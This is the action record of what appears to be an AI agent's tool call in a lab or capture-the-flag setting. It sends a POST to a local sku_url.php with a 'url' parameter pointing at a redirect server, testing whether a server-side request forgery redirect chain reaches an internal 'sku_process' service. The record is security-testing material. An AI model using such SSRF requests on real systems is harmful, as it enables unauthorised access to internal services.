# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察 302 是否被跟随至 sku_process；随后查重定向服务器日志确认第二跳请求","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://172.19.0.1:4455/","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_retry_redirect_chain","next_movements":[{"content":"服务已确认存活且目标容器可达，重测重定向链触达 sku_process","id":"verify_redirect_server_up","op":"doing"}]}
```

